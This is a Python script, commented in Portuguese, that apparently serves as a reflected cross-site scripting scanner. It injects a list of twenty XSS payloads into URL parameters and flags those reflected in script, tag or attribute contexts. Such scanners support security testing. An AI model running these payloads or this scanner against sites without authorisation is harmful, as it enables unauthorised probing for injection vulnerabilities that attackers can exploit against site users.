#!/usr/bin/env python3
"""
XSS (Cross-Site Scripting) Scanner
Testa vulnerabilidades XSS em formulários e parâmetros URL
"""

import requests
import re
from urllib.parse import urlparse, parse_qs, urlencode, urljoin
from concurrent.futures import ThreadPoolExecutor, as_completed
import time

class XSSScanner:
    def __init__(self, url, threads=5, timeout=10):
        self.url = url
        self.threads = threads
        self.timeout = timeout
        self.vulnerabilities = []
        
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Payloads XSS comuns
        self.xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')",
            "<body onload=alert('XSS')>",
            "<iframe src=javascript:alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>",
            "<select onfocus=alert('XSS') autofocus>",
            "<textarea onfocus=alert('XSS') autofocus>",
            "<keygen onfocus=alert('XSS') autofocus>",
            "<video><source onerror=alert('XSS')>",
            "<audio src=x onerror=alert('XSS')>",
            "<details open ontoggle=alert('XSS')>",
            "'\"><script>alert('XSS')</script>",
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            "<img src=\"x\" onerror=\"alert('XSS')\">",
            "<svg/onload=alert('XSS')>",
            "<marquee onstart=alert('XSS')>",
            "<div onmouseover=alert('XSS')>",
            "<style onload=alert('XSS')>"
        ]
    
    def test_parameter(self, param_name, param_value, payload):
        """Testa um parâmetro específico com um payload"""
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        # Substitui o valor do parâmetro pelo payload
        params[param_name] = [payload]
        
        # Reconstrói URL
        new_query = urlencode(params, doseq=True)
        test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
        
        try:
            response = self.session.get(test_url, timeout=self.timeout, allow_redirects=False)
            
            # Verifica se o payload aparece na resposta (reflected XSS)
            if payload in response.text:
                # Verifica se está em contexto perigoso
                if self.is_dangerous_context(response.text, payload):
                    return {
                        'parameter': param_name,
                        'payload': payload,
                        'url': test_url,
                        'type': 'Reflected XSS',
                        'vulnerable': True,
                        'response_length': len(response.text)
                    }
            
            return None
            
        except Exception as e:
            return None
    
    def is_dangerous_context(self, response_text, payload):
        """Verifica se o payload está em contexto perigoso"""
        # Procura o payload na resposta
        pattern = re.escape(payload)
        matches = list(re.finditer(pattern, response_text, re.IGNORECASE))
        
        for match in matches:
            start = max(0, match.start() - 50)
            end = min(len(response_text), match.end() + 50)
            context = response_text[start:end]
            
            # Verifica se está dentro de tags HTML
            if re.search(r'<[^>]*' + re.escape(payload) + r'[^>]*>', context, re.IGNORECASE):
                return True
            
            # Verifica se está em atributos
            if re.search(r'=\s*["\']?' + re.escape(payload) + r'["\']?', context, re.IGNORECASE):
                return True
            
            # Verifica se está em script tags
            if re.search(r'<script[^>]*>.*' + re.escape(payload) + r'.*</script>', context, re.IGNORECASE):
                return True
        
        return False
    
    def scan(self):
        """Executa o scan de XSS"""
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        if not params:
            return []
        
        print(f"Testando {len(params)} parâmetros com {len(self.xss_payloads)} payloads...")
        
        vulnerabilities = []
        tested = 0
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            
            for param_name in params.keys():
                for payload in self.xss_payloads:
                    future = executor.submit(self.test_parameter, param_name, params[param_name][0], payload)
                    futures.append(future)
            
            for future in as_completed(futures):
                tested += 1
                result = future.result()
                if result and result.get('vulnerable'):
                    vulnerabilities.append(result)
                    print(f"[!] XSS encontrado em parâmetro '{result['parameter']}' com payload: {result['payload'][:50]}")
        
        self.vulnerabilities = vulnerabilities
        return vulnerabilities
    
    def save_results(self, filename='xss_results.txt'):
        """Salva resultados"""
        with open(filename, 'w', encoding='utf-8') as f:
            f.write("=== RESULTADOS DO SCAN XSS ===\n\n")
            f.write(f"URL: {self.url}\n")
            f.write(f"Vulnerabilidades encontradas: {len(self.vulnerabilities)}\n\n")
            
            for vuln in self.vulnerabilities:
                f.write(f"Parâmetro: {vuln['parameter']}\n")
                f.write(f"Tipo: {vuln['type']}\n")
                f.write(f"Payload: {vuln['payload']}\n")
                f.write(f"URL: {vuln['url']}\n\n")
        
        return filename

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description='Scanner de XSS')
    parser.add_argument('url', help='URL com parâmetros para testar')
    parser.add_argument('-t', '--threads', type=int, default=5, help='Threads')
    parser.add_argument('-o', '--output', help='Arquivo de saída')
    
    args = parser.parse_args()
    
    scanner = XSSScanner(args.url, args.threads)
    vulnerabilities = scanner.scan()
    
    print(f"\nTotal de vulnerabilidades XSS encontradas: {len(vulnerabilities)}")
    
    if args.output:
        scanner.save_results(args.output)

if __name__ == '__main__':
    main()

